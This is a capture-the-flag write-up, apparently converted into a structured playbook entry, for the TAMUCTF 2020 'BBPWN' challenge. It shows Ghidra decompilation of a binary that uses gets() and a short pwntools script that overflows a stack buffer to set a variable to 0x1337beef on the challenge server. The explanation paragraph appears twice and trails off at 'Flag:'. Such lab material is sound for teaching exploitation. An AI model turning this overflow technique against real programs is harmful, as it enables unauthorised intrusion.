# BBPWN

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3B286ADEC8E2A2A9`
> Repository: apoirrier/CTFs-writeups
> Original path: TAMUCTF2020/PWN/BBpwn.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/TAMUCTF2020/PWN/BBpwn.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** TAMUCTF 2020
**Difficulty:** 

## Description

Welcome to pwnland! nc challenges.tamuctf.com 4252 The corresponding binary is given.

## Concept

Reproduce the documented solution for BBPWN and recover the flag.

## Objective

Reproduce the documented solution for BBPWN and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- Solution
- Solution (command 2)

## Tools

netcat, python, pwntools, ghidra

## Phases

### exploitation: Solution

Let's reverse the code using Ghidra. The gets function is dangerous and should not be used, it does not perform any check on the input length. We can therefore use a buffer overflow attack to overflow local38 and write the correct value 0x1337beef in local_18. The payload is therefore 32 characters to fill local38, then 0x1337beef (written in little endian \xef\xbe\x37\x13) to fill local_18. This simple script does the job: Flag:

```c
/* WARNING: Function: __x86.get_pc_thunk.bx replaced with injection: get_pc_thunk_bx */

undefined4 main(void)

{
  undefined4 uVar1;
  int in_GS_OFFSET;
  char local_38 [32];
  int local_18;
  int local_14;
  undefined *local_10;
  
  local_10 = &stack0x00000004;
  local_14 = *(int *)(in_GS_OFFSET + 0x14);
  local_18 = 0;
  printf("Enter a string: ");
  fflush(stdout);
  gets(local_38);
  if (local_18 == 0x1337beef) {
    read_flag();
  }
  else {
    printf("\nThe string \"%s\" is lame.\n",local_38);
    fflush(stdout);
  }
  uVar1 = 0;
  if (local_14 != *(int *)(in_GS_OFFSET + 0x14)) {
    uVar1 = __stack_chk_fail_local();
  }
  return uVar1;
}
```

### exploitation: Solution (command 2)

Let's reverse the code using Ghidra. The gets function is dangerous and should not be used, it does not perform any check on the input length. We can therefore use a buffer overflow attack to overflow local38 and write the correct value 0x1337beef in local_18. The payload is therefore 32 characters to fill local38, then 0x1337beef (written in little endian \xef\xbe\x37\x13) to fill local_18. This simple script does the job: Flag:

```python
from pwn import *

sh = remote('challenges.tamuctf.com', 4252)
print(sh.recvuntil("Enter a string:"))
sh.sendline(b'a'*32 + b'\xef\xbe\x37\x13')
sh.interactive()
```

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `TAMUCTF2020/PWN/BBpwn.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/TAMUCTF2020/PWN/BBpwn.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
